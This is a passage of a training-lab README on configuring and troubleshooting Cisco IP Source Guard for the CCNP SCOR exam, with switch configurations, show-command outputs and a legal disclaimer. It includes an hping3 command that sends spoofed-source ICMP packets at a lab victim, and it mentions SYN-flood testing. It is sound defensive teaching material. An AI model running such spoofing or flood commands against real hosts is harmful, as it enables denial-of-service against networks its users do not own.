✅ **PASS** - Traffic allowed (source IP matches binding)

---

#### **Test 2: Spoofed Traffic (Should Fail)**

```bash
# Try to spoof different source IP
kali@kali:~$ sudo hping3 -1 -a 10.0.0.1 192.168.1.183 -c 4

HPING 192.168.1.183 (eth0 192.168.1.183): icmp mode set, 28 headers + 0 data bytes

--- 192.168.1.183 hping statistic ---
4 packets transmitted, 0 packets received, 100% packet loss
```

🛡️ **BLOCKED** - IPSG dropped all packets

**On switch:**
```cisco
Switch# show interface ethernet 0/1 | include drops
  Input queue: 0/75/0/4 (size/max/drops/flushes)
                          ↑
                    4 packets dropped
```

---

#### **Test 3: Verify with tcpdump on Victim**

```bash
# On victim server
victim@server:~$ sudo tcpdump -i eth0 src 10.0.0.1 -c 10

tcpdump: verbose output suppressed, use -v or -vv for full protocol decode
listening on eth0, link-type EN10MB (Ethernet), capture size 262144 bytes

(No packets captured - IPSG blocked them at the switch!)

0 packets captured
0 packets received by filter
0 packets dropped by kernel
```

✅ **SUCCESS** - Spoofed packets never reached victim

---

## 📝 Complete Configuration Guide

### Full Working Configuration Example

```cisco
!
! ========== IP SOURCE GUARD CONFIGURATION ==========
!
hostname SCOR-IPSG-Switch
!
! Enable DHCP Snooping (prerequisite for IPSG)
ip dhcp snooping
ip dhcp snooping vlan 1
no ip dhcp snooping information option
ip dhcp snooping database flash:dhcp_snooping.db
!
! Static IP Source Bindings (for non-DHCP devices)
ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface Ethernet0/2
ip source binding AABB.CCDD.EE50 vlan 1 192.168.1.50 interface Ethernet0/1
!
! ========== INTERFACE CONFIGURATION ==========
!
! Trusted port to Router/Gateway (no IPSG)
interface GigabitEthernet0/24
 description ** ROUTER - TRUSTED **
 switchport mode access
 ip dhcp snooping trust
 no ip verify source
!
! Attacker port (IPSG enabled)
interface Ethernet0/1
 description ** ATTACKER - IPSG ENABLED **
 switchport mode access
 switchport access vlan 1
 ip verify source
 ip dhcp snooping limit rate 10
!
! Victim server port (IPSG enabled - PROTECTED)
interface Ethernet0/2
 description ** VICTIM SERVER - IPSG PROTECTED **
 switchport mode access
 switchport access vlan 1
 ip verify source
 ip dhcp snooping limit rate 10
!
! Client ports (IPSG enabled - DHCP clients)
interface range Ethernet0/3-10
 description ** CLIENTS - IPSG ENABLED **
 switchport mode access
 switchport access vlan 1
 ip verify source
 ip dhcp snooping limit rate 10
!
end
!
copy running-config startup-config
!
```

---

### Configuration with IP+MAC Verification (Enhanced)

```cisco
!
! ========== ENHANCED IPSG WITH PORT SECURITY ==========
!
! Victim server port with IP+MAC verification
interface Ethernet0/2
 description ** VICTIM - IP+MAC VERIFICATION **
 switchport mode access
 switchport access vlan 1
 !
 ! Enable port security (required for IP+MAC)
 switchport port-security
 switchport port-security maximum 1
 switchport port-security violation restrict
 switchport port-security mac-address sticky
 !
 ! Enable IP+MAC verification
 ip verify source port-security
 !
 ! Rate limiting
 ip dhcp snooping limit rate 10
!
! Static binding with MAC
ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface Ethernet0/2
!
end
```

---

### Configuration for Mixed Environment (DHCP + Static)

```cisco
!
! ========== MIXED DHCP AND STATIC IP ENVIRONMENT ==========
!
! DHCP Snooping for dynamic clients
ip dhcp snooping
ip dhcp snooping vlan 1,10,20
!
! Static bindings for servers
ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface Ethernet0/2
ip source binding 000C.29XX.XX84 vlan 1 192.168.1.184 interface Ethernet0/3
ip source binding 000C.29XX.XX85 vlan 1 192.168.1.185 interface Ethernet0/4
!
! DHCP server port (trusted, no IPSG)
interface Ethernet0/20
 description ** DHCP SERVER **
 ip dhcp snooping trust
 no ip verify source
!
! Static IP servers (IPSG with static bindings)
interface range Ethernet0/2-4
 description ** STATIC IP SERVERS **
 ip verify source
!
! DHCP clients (IPSG with dynamic bindings)
interface range Ethernet0/5-15
 description ** DHCP CLIENTS **
 ip verify source
!
end
```

---

## 📚 CCNP SCOR Exam Topics

This lab covers the following **CCNP SCOR 350-701** exam objectives:

### 3.0 Network Security (20%)

#### 3.2 Configure and verify network infrastructure security methods

**Specifically:**
- ✅ **3.2.a Layer 2 methods**
  - IP Source Guard (IPSG) ⭐ **HIGH PRIORITY**
  - DHCP Snooping (prerequisite for IPSG)
  - Port security (for IP+MAC verification)
  - Integration of security features

---

### Exam Topic Breakdown

| Topic | Exam Weight | Lab Coverage | Importance |
|-------|-------------|--------------|------------|
| **IPSG Configuration** | HIGH | ✅ Complete | CRITICAL |
| **Static IP Bindings** | HIGH | ✅ Complete | CRITICAL |
| **IPSG Verification** | HIGH | ✅ Complete | CRITICAL |
| **IP Spoofing Attacks** | MEDIUM | ✅ Complete | IMPORTANT |
| **DHCP Snooping Integration** | HIGH | ✅ Complete | CRITICAL |
| **IP+MAC Verification** | MEDIUM | ✅ Complete | IMPORTANT |
| **Troubleshooting IPSG** | MEDIUM | ✅ Complete | IMPORTANT |

---

### Exam Preparation Checklist

**Configuration Skills:**
- [ ] Enable IP Source Guard on access ports
- [ ] Create static IP source bindings
- [ ] Configure IP+MAC verification with port security
- [ ] Integrate IPSG with DHCP snooping
- [ ] Verify IPSG is blocking spoofed traffic
- [ ] Troubleshoot IPSG issues

**Verification Skills:**
- [ ] `show ip verify source`
- [ ] `show ip source binding`
- [ ] `show ip verify source interface <interface>`
- [ ] `show interface <interface> | include drops`
- [ ] `debug ip verify source packet`

**Conceptual Understanding:**
- [ ] How IP spoofing works
- [ ] IPSG validation process
- [ ] Static vs dynamic bindings
- [ ] IP-only vs IP+MAC modes
- [ ] Integration with DHCP snooping
- [ ] Limitations of IPSG

---

### Study Tips for SCOR 350-701

1. **Understand the attack first** - Know how IP spoofing and DoS attacks work
2. **Master static bindings** - Syntax is frequently tested
3. **Know the prerequisites** - IPSG requires DHCP snooping
4. **Practice verification** - Know all show commands by heart
5. **Understand dependencies** - IPSG, DHCP snooping, port security work together
6. **Lab practice is critical** - Configure IPSG multiple times until it's automatic
7. **Know limitations** - IPSG only works on local switch, not across routers

---

## 🔍 Troubleshooting

### Issue 1: All Traffic Being Blocked

**Symptoms:**
- Legitimate clients cannot communicate
- `show ip verify source` shows `deny-all`
- Connectivity completely broken

**Diagnosis:**
```cisco
Switch# show ip verify source

Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip           active       deny-all         permit-all         1
                                     ↑
                                  NO BINDING!
```

**Cause:** No IP source bindings exist for the port

**Solutions:**

```cisco
! Option 1: Add static binding
Switch(config)# ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface ethernet 0/2

! Option 2: Ensure DHCP snooping has bindings
Switch# show ip dhcp snooping binding

! Option 3: Temporarily disable IPSG for testing
Switch(config)# interface ethernet 0/2
Switch(config-if)# no ip verify source
```

---

### Issue 2: DHCP Clients Not Working

**Symptoms:**
- DHCP clients cannot get IP addresses
- Static IPs work, but DHCP fails
- No dynamic bindings created

**Diagnosis:**
```cisco
Switch# show ip dhcp snooping binding
! Output: (empty or missing DHCP bindings)

Switch# show ip source binding
! Shows only static bindings, no dhcp-snooping type
```

**Cause:** DHCP snooping not properly configured

**Solutions:**

```cisco
! Verify DHCP snooping is enabled
Switch# show ip dhcp snooping

! Enable DHCP snooping if needed
Switch(config)# ip dhcp snooping
Switch(config)# ip dhcp snooping vlan 1

! Trust port to DHCP server
Switch(config)# interface gigabitethernet 0/24
Switch(config-if)# ip dhcp snooping trust

! Force client to renew DHCP
! On client: ipconfig /release && ipconfig /renew (Windows)
! On client: sudo dhclient -r && sudo dhclient (Linux)
```

---

### Issue 3: Binding Exists But Traffic Still Dropped

**Symptoms:**
- Static binding configured
- `show ip source binding` shows correct entry
- Traffic still being dropped

**Diagnosis:**
```cisco
Switch# show ip source binding
MacAddress          IpAddress        Lease(sec)  Type           VLAN  Interface
------------------  ---------------  ----------  -------------  ----  --------------------
000C.29XX.XX83      192.168.1.183    infinite    static         1     Ethernet0/2

Switch# show ip verify source interface ethernet 0/2
Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip           active       192.168.1.183    permit-all         1

Switch# show interface ethernet 0/2 | include drops
  Input queue: 0/75/0/12345 (size/max/drops/flushes)
```

**Possible Causes:**

1. **MAC address mismatch** (if using IP+MAC mode)
2. **VLAN mismatch**
3. **Wrong interface in binding**

**Solutions:**

```cisco
! Verify client's actual MAC and IP
Switch# show mac address-table interface ethernet 0/2

! Delete and recreate binding with correct parameters
Switch(config)# no ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface ethernet 0/2
Switch(config)# ip source binding <CORRECT-MAC> vlan 1 192.168.1.183 interface ethernet 0/2

! Verify ARP table on victim to get MAC
! On victim: arp -a (Windows) or ip neigh show (Linux)
```

---

### Issue 4: IP+MAC Verification Not Working

**Symptoms:**
- Configured `ip verify source port-security`
- Still shows `ip` filter type, not `ip-mac`
- MAC validation not happening

**Diagnosis:**
```cisco
Switch# show ip verify source interface ethernet 0/2

Interface  Filter-type  Filter-mode  IP-address       Mac-address        Vlan
---------  -----------  -----------  ---------------  -----------------  ----
Et0/2      ip           active       192.168.1.183    permit-all         1
           ↑                                          ↑
      Should be "ip-mac"                      Should show specific MAC
```

**Cause:** Port security not properly configured

**Solutions:**

```cisco
! Ensure port security is enabled
Switch(config)# interface ethernet 0/2
Switch(config-if)# switchport port-security
Switch(config-if)# switchport port-security maximum 1
Switch(config-if)# switchport port-security mac-address sticky

! Then enable IP+MAC verification
Switch(config-if)# ip verify source port-security

! Verify
Switch# show ip verify source interface ethernet 0/2
! Should now show "ip-mac" filter type
```

---

### Issue 5: Cannot Add Static Binding

**Symptoms:**
- Command rejected or error message
- Binding doesn't appear in table

**Common Errors:**

```cisco
Switch(config)# ip source binding 00:0C:29:XX:XX:83 vlan 1 192.168.1.183 interface ethernet 0/2
                                                                       ^
% Invalid input detected at '^' marker.
```

**Cause:** Incorrect MAC address format

**Solution:**

```cisco
! WRONG formats:
! 00:0C:29:XX:XX:83 (colons not allowed)
! 00-0C-29-XX-XX-83 (dashes not allowed)

! CORRECT format:
Switch(config)# ip source binding 000C.29XX.XX83 vlan 1 192.168.1.183 interface ethernet 0/2
                                   ↑
                            Use dots, no colons/dashes
```

---

### Issue 6: High Drop Rate on Legitimate Traffic

**Symptoms:**
- Intermittent connectivity
- Some packets pass, some drop
- No obvious binding mismatch

**Diagnosis:**
```cisco
Switch# show ip verify source interface ethernet 0/2
! Shows correct binding

Switch# show interface ethernet 0/2 | include drops
  Input queue: 0/75/0/5678 (size/max/drops/flushes)
  ! Drops increasing over time
```

**Possible Causes:**

1. **IP address changed** (client renewed DHCP with new IP)
2. **MAC address changed** (VM MAC randomization, NIC replacement)
3. **VLAN mismatch**

**Solutions:**

```cisco
! Force DHCP renewal to update binding
! On client: ipconfig /release && ipconfig /renew

! Check for multiple IPs on same MAC
Switch# show ip dhcp snooping binding | include <MAC>

! Clear stale bindings
Switch# clear ip dhcp snooping binding

! Check if client is on correct VLAN
Switch# show mac address-table interface ethernet 0/2
Switch# show interface ethernet 0/2 switchport
```

---

## 💻 Lab Requirements

### Hardware Requirements

**Minimum Configuration:**
- 1x Cisco switch supporting IPSG (2960, 3560, 3750 or higher)
- 1x Kali Linux machine (attacker)
- 1x Ubuntu/Windows server (victim)
- 1x Optional router/gateway
- Ethernet cables

**Recommended Configuration:**
- 1x Cisco Catalyst 3560 or 3750 switch
- 1x Kali Linux VM (4GB RAM, 2 vCPU)
- 1x Ubuntu 20.04 LTS server (victim)
- 1x Windows 10 client (additional testing)
- GNS3 or EVE-NG for virtualization

---

### Software Requirements

#### Kali Linux (Attacker)

```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install hping3
sudo apt install hping3 -y

# Install additional tools
sudo apt install \
    nmap \
    wireshark \
    tcpdump \
    netcat \
    net-tools

# Verify hping3 installation
hping3 --version
# Output: hping3 version 3.0.0-alpha
```

---

#### Cisco IOS Requirements

| Feature | Minimum IOS Version | Recommended |
|---------|---------------------|-------------|
| **IP Source Guard** | 12.2(55)SE | 15.0 or higher |
| **DHCP Snooping** | 12.2(55)SE | 15.0 or higher |
| **Port Security** | 12.2(55)SE | 15.0 or higher |

**Verify IOS Version:**
```cisco
Switch# show version
Cisco IOS Software, C3560 Software (C3560-IPSERVICESK9-M), Version 15.0(2)SE11
```

---

#### Victim Server Setup

**Ubuntu Server:**
```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install FTP server (for SYN flood testing)
sudo apt install vsftpd -y

# Enable and start FTP
sudo systemctl enable vsftpd
sudo systemctl start vsftpd

# Install monitoring tools
sudo apt install \
    htop \
    iftop \
    nethogs \
    tcpdump

# Configure static IP
sudo nano /etc/netplan/00-installer-config.yaml

# Example netplan config:
network:
  version: 2
  ethernets:
    eth0:
      addresses:
        - 192.168.1.183/24
      gateway4: 192.168.1.1
      nameservers:
        addresses: [8.8.8.8, 8.8.4.4]

# Apply configuration
sudo netplan apply
```

---

### Network Prerequisites

✅ All devices on same Layer 2 network  
✅ Basic IP connectivity verified  
✅ Console/SSH access to switch  
✅ Administrative access to all devices  
✅ DHCP server operational (can be router or dedicated)  

---

## 📖 Additional Resources

### Official Cisco Documentation

- [IP Source Guard Configuration Guide](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst2960/software/release/12-2_55_se/configuration/guide/scg_2960/swipsg.html)
- [CCNP Security SCOR 350-701 Official Cert Guide](https://www.ciscopress.com/store/ccnp-security-securing-networks-with-cisco-firepower-9780136595380)
- [Cisco Layer 2 Security Best Practices](https://www.cisco.com/c/en/us/support/docs/switches/catalyst-6500-series-switches/116904-configure-catalyst-00.html)

---

### Attack Tools Documentation

- [hping3 Official Documentation](http://www.hping.org/)
- [hping3 Man Page](https://linux.die.net/man/8/hping3)
- [Kali Linux Tools](https://www.kali.org/tools/)

---

### Training Resources

**Official Cisco:**
- [Cisco Learning Network - SCOR](https://learningnetwork.cisco.com/s/scor-exam-topics)
- [Cisco Press - CCNP Security](https://www.ciscopress.com/)

**Video Training:**
- [INE CCNP Security](https://ine.com/collections/ccnp-security-training)
- [CBT Nuggets CCNP Security](https://www.cbtnuggets.com/certification-playlist/cisco-ccnp-security)
- [NetworkChuck - DoS Attacks](https://www.youtube.com/c/NetworkChuck)

---

### Community Resources

- [Reddit r/ccnp](https://www.reddit.com/r/ccnp/)
- [Cisco Community Forums](https://community.cisco.com/)
- [NetworkLessons - IPSG Tutorial](https://networklessons.com/cisco/ccnp-switch/ip-source-guard)

---

## ⚠️ Legal and Ethical Disclaimer

### CRITICAL WARNING

The attack techniques demonstrated in this repository are for **EDUCATIONAL PURPOSES ONLY**.

**UNAUTHORIZED use of DoS attacks or IP spoofing is ILLEGAL** and may result in:

⚖️ **Federal prosecution** under Computer Fraud and Abuse Act (CFAA)  
⚖️ **Criminal charges** for computer crimes  
⚖️ **Civil liability** for damages  
⚖️ **Academic expulsion**  
⚖️ **Loss of professional certifications**  
⚖️ **Employment termination**  
⚖️ **Imprisonment** and financial penalties  

---

### Authorized Use Only

Use these techniques ONLY in:

✅ Your own lab environment  
✅ Authorized penetration testing with signed contracts  
✅ Educational institutions with supervision  
✅ CCNP SCOR exam preparation labs  

---

### Ethical Guidelines

1. ✅ **Obtain written authorization** before testing
2. ✅ **Stay within defined scope**
3. ✅ **Minimize impact** to systems
4. ✅ **Report findings responsibly**
5. ✅ **Document all activities**
6. ✅ **Never access unauthorized systems**

---

## 🤝 Contributing

Contributions welcome! Please:

1. Fork the repository
2. Create feature branch (`git checkout -b feature/improvement`)
3. Commit changes (`git commit -am 'Add IPSG scenario'`)
4. Push to branch (`git push origin feature/improvement`)
5. Create Pull Request

---

## 📄 License

Educational Use License  
© 2025 CCNP Security Lab Series  
Free for educational and non-commercial use

---

## 📧 Contact

**GitHub Issues:** [Report an issue](https://github.com/yourusername/ccnp-scor-ipsg-lab/issues)  
**Email:** scor-labs@example.com

---

## 🎓 Acknowledgments

- **Cisco Systems** - Documentation and certification
- **Kali Linux Team** - Security testing tools
- **hping3 Developers** - Packet crafting tool
- **CCNP Community** - Shared knowledge

---

## 📊 Lab Statistics

| Metric | Value |
|--------|-------|
| **Difficulty Level** | Intermediate |
| **Estimated Time** | 3-5 hours |
| **SCOR Exam Relevance** | ⭐⭐⭐⭐⭐ (CRITICAL) |
| **Hands-On Practice** | 80% |
| **Theory Coverage** | 20% |
| **Attack Scenarios** | 2 (ICMP + SYN Flood) |
| **Defense Techniques** | 1 (IP Source Guard) |

---

## ✅ Lab Completion Checklist

### Setup Phase
- [ ] Lab topology built
- [ ] All devices configured with IPs
- [ ] Basic connectivity verified
- [ ] DHCP snooping enabled
- [ ] hping3 installed on Kali

### Attack Phase (Before IPSG)
- [ ] ICMP flood executed successfully
- [ ] SYN flood executed successfully
- [ ] Victim impact observed and documented
- [ ] Attack traffic captured (Wireshark)
- [ ] Screenshots taken

### Defense Phase
- [ ] IPSG enabled on access ports
- [ ] Static bindings configured
- [ ] DHCP bindings verified
- [ ] Configuration saved

### Verification Phase
- [ ] IPSG status verified
- [ ] Bindings table checked
- [ ] Attacks re-attempted
- [ ] Spoofed traffic blocked
- [ ] Legitimate traffic allowed
- [ ] Drop counters verified

### Documentation
- [ ] Lab report completed
- [ ] Attack vs defense comparison documented
- [ ] Configuration backed up
- [ ] Lessons learned noted

---

## 🎯 Key Takeaways

1. ✅ **IP spoofing is trivial without IPSG** - Any attacker can forge source IPs
2. ✅ **IPSG validates at Layer 2** - Prevents spoofing before routing
3. ✅ **DHCP snooping is prerequisite** - Provides dynamic binding database
4. ✅ **Static bindings required for static IPs** - Manual configuration needed
5. ✅ **IP+MAC mode adds extra security** - Validates both IP and MAC
6. ✅ **IPSG is port-specific** - Each port validated independently
7. ✅ **Defense in depth matters** - Combine IPSG with ACLs, rate limiting, uRPF
8. ✅ **Legitimate traffic still needs protection** - Use rate limiting even with IPSG
9. ✅ **Regular verification essential** - Monitor bindings and drops
10. ✅ **Layer 2 security is critical** - Don't neglect switch security

---

**🔒 Use this knowledge to protect networks, not attack them!**

**Good luck with your CCNP SCOR 350-701 exam! 🚀**
